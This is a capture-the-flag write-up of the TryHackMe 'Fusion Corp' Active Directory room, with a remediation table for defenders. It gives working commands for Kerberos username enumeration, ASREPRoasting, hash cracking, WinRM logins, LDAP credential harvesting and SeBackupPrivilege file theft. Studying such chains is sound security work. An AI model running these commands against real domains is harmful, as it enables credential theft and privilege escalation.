# TryHackMe — Fusion Corp

**Platform:** TryHackMe
**Difficulty:** Easy
**OS:** Windows (Active Directory / Domain Controller)
**Domain:** `fusion.corp`
**Skills:** Web-based username harvesting, backup file disclosure, Kerberos username enumeration (Kerbrute), ASREPRoasting, offline hash cracking, authenticated LDAP domain dumping, plaintext credential disclosure in AD attributes, `SeBackupPrivilege`/`SeRestorePrivilege` abuse

> This writeup redacts credentials and flag values, keeping the method visible without handing over the room's answers directly.

## Summary

Fusion Corp is an easy-rated Active Directory room that chains together several realistic, low-tech AD misconfigurations. A company website leaks staff names, and a forgotten backup file exposed via directory brute-forcing leaks a full list of domain usernames. One of those accounts has Kerberos pre-authentication disabled, enabling ASREPRoasting and a cracked password. That low-privilege account is then used to run an authenticated LDAP domain dump, which — because a second account had its password carelessly stored in a plaintext AD attribute — leaks a second set of credentials. That second account belongs to the Backup Operators group, holding `SeBackupPrivilege`/`SeRestorePrivilege`, which is abused to copy files directly off the Administrator's desktop without ever needing admin rights.

## Enumeration

### Nmap

A standard Active Directory Domain Controller port profile was identified, confirming the domain name **`fusion.corp`** via the LDAP/Kerberos service banners.

### Website — Staff Name Harvesting

The company website listed staff names:

```
Jhon Mickel
Andrew Arnold
Lellien Linda
Jhon Powel
```

These were converted into likely Active Directory username formats (first-initial + surname, in various cases):

```
jmickel, aarnold, llinda, jpowel  (and capitalized variants)
```

Initial attempts with Kerbrute, `rpcclient`, and `smbclient` against this short list yielded nothing.

### Directory Brute-Forcing — Backup File Disclosure

Brute-forcing the website's directory structure revealed a **`/backup`** directory, containing a file: `employees.ods`. Opening this spreadsheet revealed a much fuller list of domain usernames:

```
jmickel, aarnold, llinda, jpowel, dvroslav, tjefferson,
nmaurin, mladovic, lparker, kgarland, dpertersen
```

### Kerberos Username Validation

Running Kerbrute against this expanded list confirmed exactly one valid domain username:

```bash
kerbrute userenum --dc 10.10.121.109 -d fusion.corp users.txt
```

```
VALID USERNAME: lparker@fusion.corp
```

## Initial Access

### ASREPRoasting

`lparker` was tested for Kerberos pre-authentication status:

```bash
GetNPUsers.py fusion.corp/ -usersfile users.txt -dc-ip 10.10.121.109 -no-pass -format hashcat
```

`lparker`'s account had pre-authentication disabled, returning a crackable AS-REP hash. This was cracked offline:

```bash
hashcat -m 18200 hash.txt /usr/share/wordlists/rockyou.txt --force
```

This recovered valid credentials:

```
lparker : [REDACTED]
```

### Foothold

Checking available access with these credentials:

```bash
crackmapexec smb 10.10.121.109 -u 'lparker' -p '[REDACTED]' --shares
crackmapexec winrm 10.10.121.109 -u 'lparker' -p '[REDACTED]'
```

SMB shares yielded nothing of interest, but WinRM access was confirmed:

```bash
evil-winrm -i 10.10.121.109 -u lparker -p '[REDACTED]'
```

This provided a shell as **`lparker`**, and the first flag was retrieved from the desktop.

## Lateral Movement — `lparker` → `jmurphy`

Endpoint protection (AV) on the host blocked most common recon/enumeration scripts from running. Rather than fighting the AV, enumeration was shifted to a purely **LDAP-based, remote** approach using `ldapdomaindump`, run entirely from the attacker machine against the Domain Controller:

```bash
ldapdomaindump ldap://10.10.121.109 -u "fusion.corp\lparker" -p '[REDACTED]' --no-json --no-grep -o ldapdomaindump
```

Reviewing the dumped domain user data (`domain_users.html`) revealed that one account, **`jmurphy`**, had a plaintext password stored directly in an AD user attribute (commonly the `description` or `comment` field) — a surprisingly common real-world misconfiguration where administrators leave notes containing credentials directly on user objects:

```
jmurphy : [REDACTED]
```

### Second Foothold

```bash
evil-winrm -i 10.10.121.109 -u jmurphy -p '[REDACTED]'
```

This provided a shell as **`jmurphy`**, and a second flag was retrieved.

## Privilege Escalation

Checking share access for `jmurphy` with CrackMapExec showed considerably broader access than `lparker` had — nearly every share was readable or writable. Checking the account's privileges directly:

```cmd
whoami /priv
```

revealed two notable privileges:

```
SeBackupPrivilege
SeRestorePrivilege
```

These privileges (typically granted via membership in the built-in **Backup Operators** group) allow a user to read or write **any file on the filesystem**, bypassing normal NTFS permission checks entirely — the intended use case is backup/restore software, but it is just as usable to directly read files an attacker shouldn't otherwise have access to, including files under the Administrator's own profile.

### Exploitation

A public `SeBackupPrivilege` abuse toolkit (PowerShell cmdlets backed by native DLLs) was uploaded to the target via Evil-WinRM:

```powershell
upload SeBackupPrivilegeUtils.dll
upload SeBackupPrivilegeCmdLets.dll
```

The modules were imported:

```powershell
Import-Module C:\Users\jmurphy\Documents\SeBackupPrivilegeUtils.dll
Import-Module C:\Users\jmurphy\Documents\SeBackupPrivilegeCmdLets.dll
```

And used to copy a file directly out of the Administrator's profile, bypassing normal access control entirely by leveraging the backup privilege:

```powershell
Copy-FileSeBackupPrivilege C:\Users\Administrator\Desktop\flag.txt C:\Users\jmurphy\Documents\flag.txt
```

Reading the copied file completed the room, confirming privileged file access was achieved without ever obtaining a literal Administrator-level shell.

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Staff names exposed on a public website | Full names on a company site directly suggested AD username conventions | Avoid publishing full staff names in a format that maps predictably to internal usernames, or accept this as a given and focus hardening on the account/auth layer instead |
| Backup file (`employees.ods`) exposed via directory brute-forcing | A sensitive spreadsheet was left in a predictable, unauthenticated web-accessible location | Never store internal documents (even "just" a staff list) in a web-accessible directory; apply proper access controls and remove unneeded backup artifacts from production web roots |
| ASREPRoasting | `lparker`'s account had Kerberos pre-authentication disabled | Enable Kerberos pre-authentication for all accounts unless there's a specific, well-understood reason not to |
| Plaintext password stored in an AD attribute | `jmurphy`'s password was stored in a plaintext user attribute (e.g. description/comment field), readable by any authenticated domain user via LDAP | Never store credentials in AD object attributes; audit AD regularly for this pattern (tools like `ldapdomaindump` make it trivial for an attacker to find) |
| Backup Operators group membership (`SeBackupPrivilege`/`SeRestorePrivilege`) | A standard user account was a member of Backup Operators, effectively granting filesystem-wide read/write access | Apply least privilege — only grant Backup Operators membership to accounts that specifically require it for legitimate backup operations, and treat membership in this group as equivalent to full administrative access for risk purposes |

## Tools Used

- `nmap` — port/service scanning
- Web browser / directory brute-forcing tools — staff enumeration and backup file disclosure
- Kerbrute — Kerberos username validation
- Impacket (`GetNPUsers.py`) — ASREPRoasting
- Hashcat — offline hash cracking
- CrackMapExec — credential/access validation across SMB and WinRM
- `evil-winrm` — remote access
- `ldapdomaindump` — authenticated LDAP enumeration and attribute disclosure
- `SeBackupPrivilege` PowerShell cmdlets/DLLs — privileged file copy abuse
